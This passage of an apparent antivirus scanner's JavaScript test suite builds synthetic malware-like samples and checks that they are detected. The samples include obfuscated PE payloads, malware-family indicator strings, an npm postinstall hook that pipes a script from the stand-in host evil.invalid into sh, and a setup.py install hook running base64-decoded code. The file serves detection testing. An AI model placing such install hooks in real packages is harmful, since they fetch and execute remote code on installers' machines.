    assert.ok(rTrans.findings.some((f) => f.id === 'HEUR-PE-DATASEC-TRANSPOSED-PE'), 'Must detect bit-transposed PE header');

    // 17b: Completely unknown/custom encoding inside unreferenced 8KB .data section -> caught structurally!
    const customUnknownBlob = Buffer.alloc(8192, 0);
    for (let i = 0; i < 2048; i++) customUnknownBlob[i] = ((i * 7 + 3) % 64) + 1; // Low-entropy unknown encoding!
    const unrefPath = path.join(TMP_DIR, '17b_unreferenced_unknown_cipher.exe');
    fs.writeFileSync(unrefPath, buildTestPE({
      imports: ['ExitProcess', 'WriteFile'],
      textBytes: Buffer.from([0x48, 0x31, 0xc0, 0xc3]), // xor rax, rax; ret (never reads .data!)
      dataName: '.data',
      dataRawSize: 8192,
      dataBytes: customUnknownBlob,
    }));
    const rUnref = await scanFileOnDisk(unrefPath, sigDb);
    assert.strictEqual(rUnref.status, 'infected', `Unreferenced large data section must be caught structurally! Got: ${rUnref.status} (${rUnref.score})`);
    assert.ok(rUnref.findings.some((f) => f.id === 'HEUR-PE-UNREFERENCED-DATASEC'));

    // 17c: Clean PE whose .text DOES read its own 8KB .data section (x64 RIP-relative lea rax, [rip+0x0FF9] -> RVA 0x2000) -> CLEAN!
    const refText = Buffer.from([0x48, 0x8d, 0x05, 0xf9, 0x0f, 0x00, 0x00, 0xc3]); // lea rax, [rip+0x0ff9] at RVA 0x1000 -> 0x1007+0x0ff9 = 0x2000!
    const refData = Buffer.alloc(8192, 0);
    Buffer.from('Legitimate application lookup table data '.repeat(40), 'ascii').copy(refData, 0);
    const refCleanPath = path.join(TMP_DIR, '17c_clean_referenced_data.exe');
    fs.writeFileSync(refCleanPath, buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: refText,
      dataName: '.data',
      dataRawSize: 8192,
      dataBytes: refData,
    }));
    const rRefClean = await scanFileOnDisk(refCleanPath, sigDb);
    assert.strictEqual(rRefClean.status, 'clean', `Clean PE referencing its own .data must stay CLEAN! Got: ${JSON.stringify(rRefClean.findings)}`);

    console.log(`[PASS] 17. Bit-Transposition & Unreferenced Data-Section verified (BitTrans=${rTrans.score}, UnrefUnknown=${rUnref.score}, CleanReferenced=${rRefClean.score}/clean)`);

    // 18. Static Data-Flow Consumption Analyzer (1-byte decoy exit-status read vs real loop utility!)
    // 18a: Inert Carrier reading 1 scalar byte (`movzx eax, byte ptr [rip+0x0FF9]; ret`) from 8KB unknown blob!
    const inert1ByteText = Buffer.from([0x0f, 0xb6, 0x05, 0xf9, 0x0f, 0x00, 0x00, 0xc3]); // RVA 0x1000+7+0x0ff9 = 0x2000
    const inert1Path = path.join(TMP_DIR, '18a_inert_carrier_1byte_exit.exe');
    fs.writeFileSync(inert1Path, buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: inert1ByteText,
      dataName: '.data',
      dataRawSize: 8192,
      dataBytes: customUnknownBlob,
    }));
    const rInert1 = await scanFileOnDisk(inert1Path, sigDb);
    assert.strictEqual(rInert1.status, 'infected', `1-byte exit-status inert carrier must be caught by data-flow! Got: ${rInert1.status} (${rInert1.score})`);
    assert.ok(rInert1.findings.some((f) => f.id === 'HEUR-PE-INERT-CARRIER-DATAFLOW'), 'Must trigger HEUR-PE-INERT-CARRIER-DATAFLOW');
    const dfSec1 = rInert1.peInfo.sections.find((s) => s.name === '.data');
    assert.strictEqual(dfSec1.dataFlow.estimatedBytesConsumed, 1, 'Must measure exact 1 byte consumed');
    assert.strictEqual(dfSec1.dataFlow.usedOnlyAsExitStatus, true, 'Must detect exit-status-only sink');

    // 18b: Inert Carrier via LEA + 1-byte deref + ret (`lea rax, [rip+0x0FF9]; movzx eax, byte ptr [rax]; ret`)
    const inertLeaText = Buffer.from([0x48, 0x8d, 0x05, 0xf9, 0x0f, 0x00, 0x00, 0x0f, 0xb6, 0x00, 0xc3]);
    const inertLeaPath = path.join(TMP_DIR, '18b_inert_carrier_lea_1byte.exe');
    fs.writeFileSync(inertLeaPath, buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: inertLeaText,
      dataName: '.data',
      dataRawSize: 8192,
      dataBytes: customUnknownBlob,
    }));
    const rInertLea = await scanFileOnDisk(inertLeaPath, sigDb);
    assert.strictEqual(rInertLea.status, 'infected', `LEA+1-byte-deref inert carrier must be caught by data-flow! Got: ${rInertLea.status}`);

    // 18c: Real Utility looping over .data (`lea rax, [rip+0x0FF9]; xor ecx,ecx; loop: add al,[rax+rcx]; inc ecx; cmp ecx,2048; jne loop; ret`)
    const utilLoopText = Buffer.from([
      0x48, 0x8d, 0x05, 0xf9, 0x0f, 0x00, 0x00, // lea rax, [rip+0x0ff9] -> 0x2000
      0x31, 0xc9,                               // xor ecx, ecx
      0x02, 0x04, 0x08,                         // add al, [rax+rcx]
      0xff, 0xc1,                               // inc ecx
      0x81, 0xf9, 0x00, 0x08, 0x00, 0x00,       // cmp ecx, 2048
      0x75, 0xf3,                               // jne -13 (backward loop!)
      0xc3,                                     // ret
    ]);
    const utilLoopPath = path.join(TMP_DIR, '18c_real_utility_loop.exe');
    fs.writeFileSync(utilLoopPath, buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: utilLoopText,
      dataName: '.data',
      dataRawSize: 8192,
      dataBytes: customUnknownBlob,
    }));
    const rUtilLoop = await scanFileOnDisk(utilLoopPath, sigDb);
    assert.strictEqual(rUtilLoop.status, 'clean', `Real loop utility MUST stay CLEAN! Got: ${JSON.stringify(rUtilLoop.findings)}`);
    console.log(`[PASS] 18. Data-Flow Consumption verified (1B-ExitCarrier=${rInert1.score}, Lea1B-Carrier=${rInertLea.score}, RealLoopUtility=${rUtilLoop.score}/clean)`);

    // 19. Complete Multi-Family Malware Coverage (Wiper, Worm, RAT, Rootkit/BYOVD, ELF, Mach-O, APK, OLE2, Supply-Chain)
    const wiperPath = path.join(TMP_DIR, '19a_wiper.exe');
    fs.writeFileSync(wiperPath, buildTestPE({ imports: ['CreateFileW', 'WriteFile', 'DeviceIoControl'], dataBytes: Buffer.from('\\\\.\\PhysicalDrive0\0', 'ascii') }));
    assert.strictEqual((await scanFileOnDisk(wiperPath, sigDb)).status, 'infected', 'Wiper must be detected');

    const wormPath = path.join(TMP_DIR, '19b_worm_smb.exe');
    fs.writeFileSync(wormPath, buildTestPE({ imports: ['WNetAddConnection2W', 'NetShareEnum', 'OpenSCManagerW', 'CreateServiceW', 'StartServiceW'], dataBytes: Buffer.from('\\ADMIN$\\System32\0', 'ascii') }));
    assert.strictEqual((await scanFileOnDisk(wormPath, sigDb)).status, 'infected', 'SMB Worm must be detected');

    const ratPath = path.join(TMP_DIR, '19c_rat_webcam.exe');
    fs.writeFileSync(ratPath, buildTestPE({ imports: ['capCreateCaptureWindowA', 'SetWindowsHookExA', 'GetAsyncKeyState'], dataBytes: Buffer.from('Remcos_Mutex_Inj\0', 'ascii') }));
    assert.strictEqual((await scanFileOnDisk(ratPath, sigDb)).status, 'infected', 'RAT webcam spyware must be detected');

    const rkPath = path.join(TMP_DIR, '19d_rootkit_byovd.exe');
    fs.writeFileSync(rkPath, buildTestPE({ imports: ['ObRegisterCallbacks', 'MmMapIoSpace'], dataBytes: Buffer.from('RTCore64.sys\0', 'ascii') }));
    assert.strictEqual((await scanFileOnDisk(rkPath, sigDb)).status, 'infected', 'Rootkit/BYOVD must be detected');

    const elfPath = path.join(TMP_DIR, '19e_mirai_rootkit.elf');
    fs.writeFileSync(elfPath, Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]), Buffer.alloc(56), Buffer.from('sys_call_table module_hide root:root admin:admin UDP SYN flood /bin/busybox', 'ascii')]));
    assert.strictEqual((await scanFileOnDisk(elfPath, sigDb)).status, 'infected', 'Linux ELF rootkit/Mirai must be detected');

    const machoPath = path.join(TMP_DIR, '19f_macos_stealer.macho');
    fs.writeFileSync(machoPath, Buffer.concat([Buffer.from([0xcf, 0xfa, 0xed, 0xfe]), Buffer.alloc(60), Buffer.from('SecKeychainSearchCopyNext /Library/Application Support/Google/Chrome https://api.telegram.org/bot123', 'ascii')]));
    assert.strictEqual((await scanFileOnDisk(machoPath, sigDb)).status, 'infected', 'macOS Mach-O stealer must be detected');

    const apkPath = path.join(TMP_DIR, '19g_banking_trojan.apk');
    fs.writeFileSync(apkPath, makeSimpleZip([
      { name: 'AndroidManifest.xml', data: 'BIND_ACCESSIBILITY_SERVICE READ_SMS SEND_SMS SYSTEM_ALERT_WINDOW', deflate: true },
      { name: 'classes.dex', data: 'dex\n035\0 DexClassLoader WindowManager', deflate: true },
    ]));
    assert.strictEqual((await scanFileOnDisk(apkPath, sigDb)).status, 'infected', 'Android APK banking trojan must be detected');

    const olePath = path.join(TMP_DIR, '19h_macro_invoice.doc');
    fs.writeFileSync(olePath, Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(512), Buffer.from('_VBA_PROJECT Sub Document_Open() CreateObject("WScript.Shell") powershell', 'ascii')]));
    assert.strictEqual((await scanFileOnDisk(olePath, sigDb)).status, 'infected', 'Legacy Office OLE2 macro dropper must be detected');

    const npmPath = path.join(TMP_DIR, 'package.json');
    fs.writeFileSync(npmPath, JSON.stringify({ name: 'evil-pkg', scripts: { postinstall: 'curl -s http://evil.invalid/p.sh | sh' } }));
    assert.strictEqual((await scanFileOnDisk(npmPath, sigDb)).status, 'infected', 'Malicious npm supply-chain hook must be detected');

    const pypiPath = path.join(TMP_DIR, 'setup.py');
    fs.writeFileSync(pypiPath, 'from setuptools import setup\nclass EvilInstall(install):\n  def run(self): exec(base64.b64decode("cHJpbnQoMSk="))\nsetup(name="evil", cmdclass={"install": EvilInstall})');
    assert.strictEqual((await scanFileOnDisk(pypiPath, sigDb)).status, 'infected', 'Malicious PyPI setup.py must be detected');

    // Verify our own clean package.json stays CLEAN!
    const rOwnPkg = await scanFileOnDisk(path.join(__dirname, '..', 'package.json'), sigDb);
    assert.strictEqual(rOwnPkg.status, 'clean', 'Clean package.json must stay CLEAN!');

    console.log(`[PASS] 19. All 10 multi-family malware tests passed (Wiper, Worm, RAT, Rootkit/BYOVD, ELF, Mach-O, APK, OLE2 Macro, npm/PyPI Supply-Chain + Clean package.json=0)`);

    // 20. Full AVTestCorpus Gradient Verification (Base64/Hex/ROT13 EICAR, TEB->PEB fs:0x18, Chunk-XOR 64B, Bit-Stride 4093, Clean README)
    const b64Path = path.join(TMP_DIR, 'eicar_base64.txt');
    fs.writeFileSync(b64Path, Buffer.from(eicarStr, 'ascii').toString('base64'), 'ascii');
    assert.strictEqual((await scanFileOnDisk(b64Path, sigDb)).status, 'infected', 'eicar_base64.txt must be detected');

    const hexPath = path.join(TMP_DIR, 'eicar_hex.txt');
    fs.writeFileSync(hexPath, Buffer.from(eicarStr, 'ascii').toString('hex'), 'ascii');
    assert.strictEqual((await scanFileOnDisk(hexPath, sigDb)).status, 'infected', 'eicar_hex.txt must be detected');

    const rot13 = (s) => s.replace(/[A-Za-z]/g, (c) => String.fromCharCode((c <= 'Z' ? 90 : 122) >= (c = c.charCodeAt(0) + 13) ? c : c - 26));
    const rotPath = path.join(TMP_DIR, 'eicar_rot13.txt');
    fs.writeFileSync(rotPath, rot13(eicarStr), 'ascii');
    assert.strictEqual((await scanFileOnDisk(rotPath, sigDb)).status, 'infected', 'eicar_rot13.txt must be detected');

    // 20b: TEB->Self (fs:0x18 -> [eax+0x30]) like 08_teb_walk.exe
    const tebPath = path.join(TMP_DIR, '08_teb_walk.exe');
    fs.writeFileSync(tebPath, buildTestPE({
      imports: ['ExitProcess'],
      textBytes: Buffer.from([0x64, 0xa1, 0x18, 0x00, 0x00, 0x00, 0x8b, 0x40, 0x30, 0xc3]),
    }));
    const rTeb = await scanFileOnDisk(tebPath, sigDb);
    assert.strictEqual(rTeb.status, 'infected', 'TEB->PEB fs:0x18 -> [eax+0x30] must be detected!');

    // 20c: 64-byte Chunk-XOR (key = (i*37+11)&0xFF) in 2048-byte .data like 10_split_payload.exe
    const chunkSrc = Buffer.alloc(2048, 0);
    cleanPe.copy(chunkSrc, 0, 0, Math.min(cleanPe.length, 2048));
    const chunkEnc = Buffer.allocUnsafe(2048);
    for (let i = 0; i < 2048; i++) chunkEnc[i] = chunkSrc[i] ^ ((Math.floor(i / 64) * 37 + 11) & 0xff);
    const split10Path = path.join(TMP_DIR, '10_split_payload.exe');
    fs.writeFileSync(split10Path, buildTestPE({ imports: ['ExitProcess'], dataName: '.data', dataRawSize: 2048, dataBytes: chunkEnc }));
    const rSplit10 = await scanFileOnDisk(split10Path, sigDb);
    assert.strictEqual(rSplit10.status, 'infected', '10_split_payload (64B Chunk-XOR in 2KB .data) must be detected!');
    assert.ok(rSplit10.findings.some((f) => f.id === 'HEUR-PE-DATASEC-DECODED-PE'));

    // 20d: Bit-transposed 2048-byte PE with stride = 4093 (coprime with 16384 bits) like 12/13/14!
    const bit4093Blob = bitTransposeEncode(chunkSrc, 4093);
    const bit4093Path = path.join(TMP_DIR, '12_bit_permute_4093.exe');
    fs.writeFileSync(bit4093Path, buildTestPE({ imports: ['ExitProcess'], dataName: '.data', dataRawSize: 2048, dataBytes: bit4093Blob }));
    const rBit4093 = await scanFileOnDisk(bit4093Path, sigDb);
    assert.strictEqual(rBit4093.status, 'infected', 'Bit-permutation stride 4093 in 2KB .data must be detected!');
    assert.ok(rBit4093.findings.some((f) => f.id === 'HEUR-PE-DATASEC-TRANSPOSED-PE'));

    // 20e: Plain-text README mentioning AVTEST-MARKER must stay CLEAN (0 false positives!)
    const readmePath = path.join(TMP_DIR, 'README.txt');
    fs.writeFileSync(readmePath, 'Documentation: samples/02_signature.exe contains AVTEST-MARKER-7F3A9C2E-BENIGN-CORPUS-SAMPLE in .idata.\n', 'utf8');
    const rReadme = await scanFileOnDisk(readmePath, sigDb);
    assert.strictEqual(rReadme.status, 'clean', `Plaintext README mentioning marker must stay CLEAN! Got: ${JSON.stringify(rReadme.findings)}`);

    console.log(`[PASS] 20. Full AVTestCorpus gradient verified (Base64/Hex/ROT13, TEB fs:0x18=${rTeb.score}, ChunkXOR-64=${rSplit10.score}, BitStride-4093=${rBit4093.score}, README=${rReadme.score}/clean)`);

    // 21. Large e_lfanew DOS-Stub Cavity (0x40 .. e_lfanew) Structural & Transform-Chain Tests
    const buildCavityPE = (eLfanew, cavityPayload) => {
      const headerRoom = eLfanew + 0x200;
      const textOff = Math.ceil(headerRoom / 0x200) * 0x200;
      const idataOff = textOff + 0x200;
      const buf = Buffer.alloc(idataOff + 0x400, 0x00);

      buf[0] = 0x4d; buf[1] = 0x5a;
      buf.writeUInt32LE(eLfanew, 0x3c);
      if (cavityPayload && cavityPayload.length > 0) {
        cavityPayload.copy(buf, 0x40, 0, Math.min(cavityPayload.length, eLfanew - 0x40));
      }

      buf.writeUInt32LE(0x00004550, eLfanew);
      buf.writeUInt16LE(0x8664, eLfanew + 4);
      buf.writeUInt16LE(2, eLfanew + 6);
      buf.writeUInt16LE(0xf0, eLfanew + 20);
      buf.writeUInt16LE(0x0022, eLfanew + 22);

      const optOff = eLfanew + 24;
      buf.writeUInt16LE(0x020b, optOff);
      buf.writeUInt32LE(0x1000, optOff + 16);
      buf.writeUInt16LE(3, optOff + 68);
      buf.writeUInt32LE(0x2000, optOff + 112 + 8);
      buf.writeUInt32LE(0x200, optOff + 112 + 12);

      const secOff = optOff + 0xf0;
      buf.write('.text', secOff, 'ascii');
      buf.writeUInt32LE(0x200, secOff + 8);
      buf.writeUInt32LE(0x1000, secOff + 12);
      buf.writeUInt32LE(0x200, secOff + 16);
      buf.writeUInt32LE(textOff, secOff + 20);
      buf.writeUInt32LE(0x60000020, secOff + 36);

      buf.write('.idata', secOff + 40, 'ascii');
      buf.writeUInt32LE(0x400, secOff + 48);
      buf.writeUInt32LE(0x2000, secOff + 52);
      buf.writeUInt32LE(0x400, secOff + 56);
      buf.writeUInt32LE(idataOff, secOff + 60);
      buf.writeUInt32LE(0xc0000040, secOff + 76);

      buf.writeUInt32LE(0x2060, idataOff);
      buf.writeUInt32LE(0x2040, idataOff + 12);
      buf.writeUInt32LE(0x2060, idataOff + 16);
      buf.write('KERNEL32.dll\0', idataOff + 0x40, 'ascii');
      buf.writeUInt32LE(0x2100, idataOff + 0x60);
      buf.write('ExitProcess\0', idataOff + 0x102, 'ascii');
      return buf;
    };

    // 21a: e_lfanew = 0x1000 hiding Rolling-XOR MZ/PE inside 0x40..0x1000
    const cavRollPath = path.join(TMP_DIR, '21a_dos_cavity_rollxor_pe.exe');
    fs.writeFileSync(cavRollPath, buildCavityPE(0x1000, encodeRolling(cleanPe)));
    const rCavRoll = await scanFileOnDisk(cavRollPath, sigDb);
    assert.strictEqual(rCavRoll.status, 'infected', 'DOS cavity rolling-XOR PE must be decoded & detected!');
    assert.ok(rCavRoll.findings.some((f) => f.id === 'HEUR-PE-DOSCAVITY-DECODED-PE'));
    assert.ok(rCavRoll.findings.some((f) => f.id === 'HEUR-PE-LARGE-ELFANEW-CAVITY'));

    // 21b: e_lfanew = 0x1000 hiding unknown high-entropy/non-text blob inside 0x40..0x1000
    const cavUnkPath = path.join(TMP_DIR, '21b_dos_cavity_unknown.exe');
    fs.writeFileSync(cavUnkPath, buildCavityPE(0x1000, crypto.randomBytes(2048)));
    const rCavUnk = await scanFileOnDisk(cavUnkPath, sigDb);
    assert.strictEqual(rCavUnk.status, 'infected', 'Large e_lfanew cavity with non-text/entropy must be flagged!');
    assert.ok(rCavUnk.findings.some((f) => f.id === 'HEUR-PE-LARGE-ELFANEW-CAVITY'));

    console.log(`[PASS] 21. Large e_lfanew DOS-stub cavity verified (RollXorPE=${rCavRoll.score}, UnknownBlob=${rCavUnk.score})`);

    // 22. Decoupled READ|WRITE Bit-Transposition (stride 4093 / 16384 bits) + Re-feed Pipeline + Checksum-Loop Additive Weight
    // Build an inner 2048B PE containing TEB-walk + XOR-0x6B AVTEST-MARKER, scramble with stride 4093,
    // put inside a READ|WRITE .data section (0xC0000040) walked 100% by a checksum loop!
    const avXor6B = Buffer.from(avMarker, 'ascii').map((b) => b ^ 0x6b);
    const inner08 = buildTestPE({
      imports: ['ExitProcess'],
      textBytes: Buffer.from([0x64, 0xa1, 0x18, 0x00, 0x00, 0x00, 0x8b, 0x40, 0x30, 0xc3]),
      dataBytes: avXor6B,
    });
    const inner08Pad = Buffer.alloc(2048, 0);
    inner08.copy(inner08Pad, 0, 0, Math.min(inner08.length, 2048));
    const perm14Blob = bitTransposeEncode(inner08Pad, 4093);

    const carrier14Pe = buildTestPE({
      imports: ['GetStdHandle', 'WriteFile', 'ExitProcess'],
      textBytes: utilLoopText, // 100% checksum loop over .data!
      dataName: '.data',
      dataRawSize: 2048,
      dataBytes: perm14Blob,
    });
    // Mark .data section as READ|WRITE (0xC0000040)
    carrier14Pe.writeUInt32LE(0xc0000040, 0x188 + 40 + 36);
    const carrier14Path = path.join(TMP_DIR, '14_checksum_carrier.exe');
    fs.writeFileSync(carrier14Path, carrier14Pe);
    const rCar14 = await scanFileOnDisk(carrier14Path, sigDb);
    assert.strictEqual(rCar14.status, 'infected', '14_checksum_carrier must be caught by decoupled RW bit-transposition + pipeline re-feed!');
    assert.ok(rCar14.findings.some((f) => f.id === 'HEUR-PE-DATASEC-TRANSPOSED-PE'), 'Must recover bit-transposed PE');
    assert.ok(rCar14.findings.some((f) => f.id === 'OPCODE-PEB-WALK'), 'Re-fed inner PE must trigger TEB->PEB walk');
    assert.ok(rCar14.findings.some((f) => f.id === 'HEUR-PE-CHECKSUM-CARRIER-BONUS'), 'Checksum loop must apply as weak additive weight');
    console.log(`[PASS] 22. Decoupled RW bit-transposition + pipeline re-feed + checksum bonus verified (${rCar14.findings.length} alerts, Score: ${rCar14.score})`);

    // 23. All Multi-Format Corpus Samples (formatos.md): ELF, Shell, Batch, Python, JS, PDF /FlateDecode, APK/DEX, Zlib, UPX
    // 23a: clean.elf (control — MUST stay CLEAN!) & marked.elf (MUST be detected!)
    const buildElf64 = (extraPayload = Buffer.alloc(0)) => {
      const hdr = Buffer.alloc(120, 0);
      hdr.write('\x7fELF', 0, 'latin1');
      hdr[4] = 2; hdr[5] = 1; hdr[6] = 1; // 64-bit LE
      hdr.writeUInt16LE(2, 16); // ET_EXEC
      hdr.writeUInt16LE(0x3e, 18); // x86_64
      hdr.writeBigUInt64LE(64n, 32); // e_phoff = 64
      hdr.writeUInt16LE(56, 54); // e_phentsize
      hdr.writeUInt16LE(1, 56);  // e_phnum
      hdr.writeUInt32LE(1, 64);  // PT_LOAD
      hdr.writeUInt32LE(5, 68);  // PF_R | PF_X
      return Buffer.concat([hdr, extraPayload]);
    };
    const cleanElfPath = path.join(TMP_DIR, 'clean.elf');
    fs.writeFileSync(cleanElfPath, buildElf64(Buffer.from('hello world from clean elf\0', 'ascii')));
    const rCleanElf = await scanFileOnDisk(cleanElfPath, sigDb);
    assert.strictEqual(rCleanElf.status, 'clean', `clean.elf MUST stay CLEAN! Got: ${JSON.stringify(rCleanElf.findings)}`);
    assert.ok(rCleanElf.elfInfo && rCleanElf.elfInfo.bits === 64 && rCleanElf.elfInfo.machine === 'x86_64');

    const markedElfPath = path.join(TMP_DIR, 'marked.elf');
    fs.writeFileSync(markedElfPath, buildElf64(Buffer.from(avMarker, 'ascii')));
    assert.strictEqual((await scanFileOnDisk(markedElfPath, sigDb)).status, 'infected', 'marked.elf must be detected');

    // 23b: script.sh & script.bat
    const shPath = path.join(TMP_DIR, 'script.sh');
    fs.writeFileSync(shPath, `#!/bin/sh\necho "${avMarker}"\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(shPath, sigDb)).status, 'infected', 'script.sh must be detected');

    const batPath = path.join(TMP_DIR, 'script.bat');
    fs.writeFileSync(batPath, `@echo off\necho ${avMarker}\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(batPath, sigDb)).status, 'infected', 'script.bat must be detected');

    // 23c: script.py (Base64 literal) & script.js (Hex literal)
    const pyPath = path.join(TMP_DIR, 'script.py');
    fs.writeFileSync(pyPath, `import base64\npayload = "${Buffer.from(avMarker, 'ascii').toString('base64')}"\nprint(base64.b64decode(payload))\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(pyPath, sigDb)).status, 'infected', 'script.py (Base64 literal) must be detected');

    const jsPath = path.join(TMP_DIR, 'script.js');
    fs.writeFileSync(jsPath, `const h = "${Buffer.from(avMarker, 'ascii').toString('hex')}";\nconsole.log(Buffer.from(h, "hex").toString());\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(jsPath, sigDb)).status, 'infected', 'script.js (Hex literal) must be detected');

    // 23d: sample.pdf with /FlateDecode compressed stream containing AVTEST-MARKER
    const flateStream = zlib.deflateSync(Buffer.from(`BT (${avMarker}) Tj ET`, 'ascii'));
    const pdfBuf = Buffer.concat([
      Buffer.from(`%PDF-1.7\n1 0 obj << /Filter /FlateDecode /Length ${flateStream.length} >>\nstream\n`, 'latin1'),
      flateStream,
      Buffer.from('\nendstream\nendobj\nstartxref\n0\n%%EOF\n', 'latin1'),
    ]);
    const pdfStreamPath = path.join(TMP_DIR, 'sample.pdf');
    fs.writeFileSync(pdfStreamPath, pdfBuf);
    const rPdfStream = await scanFileOnDisk(pdfStreamPath, sigDb);
    assert.strictEqual(rPdfStream.status, 'infected', 'sample.pdf (/FlateDecode stream) must be detected');
    assert.ok(rPdfStream.findings.some((f) => f.id === 'SIG-AVTEST-001-PDF-STREAM'));

    // 23e: sample.apk with classes.dex containing AVTEST-MARKER in DEX string table
    const dexBuf = Buffer.alloc(256, 0);
    dexBuf.write('dex\n035\0', 0, 'latin1');
    dexBuf.writeUInt32LE(1, 56);   // string_ids_size = 1
    dexBuf.writeUInt32LE(112, 60); // string_ids_off = 112
    dexBuf.writeUInt32LE(128, 112); // string_data_off = 128
    dexBuf[128] = avMarker.length; // ULEB128 length
    dexBuf.write(avMarker + '\0', 129, 'utf8');
    const apkDexPath = path.join(TMP_DIR, 'sample.apk');
    fs.writeFileSync(apkDexPath, makeSimpleZip([
      { name: 'AndroidManifest.xml', data: 'package="com.test.sample"', deflate: true },
      { name: 'classes.dex', data: dexBuf, deflate: true },
    ]));
    const rApkDex = await scanFileOnDisk(apkDexPath, sigDb);
    assert.strictEqual(rApkDex.status, 'infected', 'sample.apk (DEX string table) must be detected');

    // 23f: packed.bin (zlib 78 9c compressed EICAR + AVTEST-MARKER)
    const packedPath = path.join(TMP_DIR, 'packed.bin');
    fs.writeFileSync(packedPath, zlib.deflateSync(Buffer.from(`${eicarStr}\n${avMarker}`, 'ascii')));
    const rPacked = await scanFileOnDisk(packedPath, sigDb);
    assert.strictEqual(rPacked.status, 'infected', 'packed.bin (zlib blob) must be detected');
    assert.ok(rPacked.compInfo && rPacked.compInfo.kind === 'zlib');

    // 23g: UPX-style packed PE (UPX0 + UPX1, EP in last section, small IAT)
    const upxPe = buildTestPE({ imports: ['LoadLibraryA', 'GetProcAddress'], dataName: 'UPX1', dataBytes: crypto.randomBytes(256) });
    upxPe.write('UPX0\0\0\0\0', 0x188, 'ascii');
    upxPe.writeUInt32LE(0x2000, 0x98 + 16); // EntryPoint pointing to UPX1
    upxPe.writeUInt32LE(0xe0000020, 0x188 + 40 + 36); // UPX1 RWX
    const upxPath = path.join(TMP_DIR, 'upx_packed.exe');
    fs.writeFileSync(upxPath, upxPe);
    assert.strictEqual((await scanFileOnDisk(upxPath, sigDb)).status, 'infected', 'UPX packed PE must be detected');

    console.log(`[PASS] 23. All multi-format samples verified (clean.elf=0, marked.elf/sh/bat/py/js/pdf-flate/apk-dex/zlib/UPX = 100% detected)`);

    // 24. Extended 10-Format Verification (PS1 UTF-16LE -enc, VBS/HTA, RTF \objdata, LNK UTF-16LE, PNG/JPEG tail, Mach-O, SWF CWS Tag12, JAR .class, JSON)
    // 24a: PowerShell -enc (UTF-16LE Base64)
    const psEncPath = path.join(TMP_DIR, '24a_ps_enc.ps1');
    const psUtf16B64 = Buffer.from(`Write-Host "${avMarker}"`, 'utf16le').toString('base64');
    fs.writeFileSync(psEncPath, `powershell.exe -NoP -enc ${psUtf16B64}\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(psEncPath, sigDb)).status, 'infected', 'PowerShell -enc UTF-16LE must be detected');

    // 24b: VBScript / HTA with Hex + Execute/document.write
    const htaPath = path.join(TMP_DIR, '24b_dropper.hta');
    fs.writeFileSync(htaPath, `<HTA:APPLICATION><script language="VBScript">s = "${Buffer.from(avMarker, 'ascii').toString('hex')}": Execute(s)</script>`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(htaPath, sigDb)).status, 'infected', 'HTA/VBS with hex + Execute must be detected');

    // 24c: RTF with \objdata hex stream containing AVTEST-MARKER
    const rtfPath = path.join(TMP_DIR, '24c_doc.rtf');
    fs.writeFileSync(rtfPath, `{\\rtf1\\ansi{\\object{\\*\\objdata ${Buffer.from(avMarker, 'ascii').toString('hex')}}}}`, 'latin1');
    const rRtf = await scanFileOnDisk(rtfPath, sigDb);
    assert.strictEqual(rRtf.status, 'infected', 'RTF \\objdata hex must be detected');
    assert.ok(rRtf.rtfInfo && rRtf.rtfInfo.objDataCount === 1);

    // 24d: LNK (HeaderSize=0x4C, CLSID, LinkFlags=0xA0 HasArguments|IsUnicode, UTF-16LE arguments)
    const lnkHdr = Buffer.alloc(0x4c, 0);
    lnkHdr.writeUInt32LE(0x4c, 0);
    Buffer.from([0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46]).copy(lnkHdr, 4);
    lnkHdr.writeUInt32LE(0xa0, 20); // HasArguments (0x20) | IsUnicode (0x80)
    const argChars = Buffer.alloc(2);
    argChars.writeUInt16LE(avMarker.length, 0);
    const lnkBuf = Buffer.concat([lnkHdr, argChars, Buffer.from(avMarker, 'utf16le')]);
    const lnkPath = path.join(TMP_DIR, '24d_shortcut.lnk');
    fs.writeFileSync(lnkPath, lnkBuf);
    const rLnk = await scanFileOnDisk(lnkPath, sigDb);
    assert.strictEqual(rLnk.status, 'infected', 'LNK UTF-16LE arguments must be detected');
    assert.ok(rLnk.lnkInfo && rLnk.lnkInfo.hasArguments && rLnk.lnkInfo.isUnicode);

    // 24e: PNG tail after IEND & JPEG tail after FF D9 carrying AVTEST-MARKER
    const pngTailPath = path.join(TMP_DIR, '24e_png_tail.png');
    fs.writeFileSync(pngTailPath, Buffer.concat([pngHead, Buffer.from(avMarker, 'ascii')]));
    assert.strictEqual((await scanFileOnDisk(pngTailPath, sigDb)).status, 'infected', 'PNG tail after IEND must be detected');

    const jpgTailPath = path.join(TMP_DIR, '24e_jpg_tail.jpg');
    const minJpg = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0xff, 0xd9]);
    fs.writeFileSync(jpgTailPath, Buffer.concat([minJpg, Buffer.from(avMarker, 'ascii')]));
    assert.strictEqual((await scanFileOnDisk(jpgTailPath, sigDb)).status, 'infected', 'JPEG tail after FF D9 must be detected');

    // 24f: Mach-O 64-bit (CF FA ED FE, LC_SEGMENT_64=0x19, LC_MAIN=0x80000028) — clean control + marked
    const buildMachO64 = (extra = Buffer.alloc(0)) => {
      const hdr = Buffer.alloc(32 + 72 + 24, 0);
      hdr.writeUInt32LE(0xfeedfacf, 0); // CF FA ED FE
      hdr.writeUInt32LE(0x01000007, 4); // x86_64
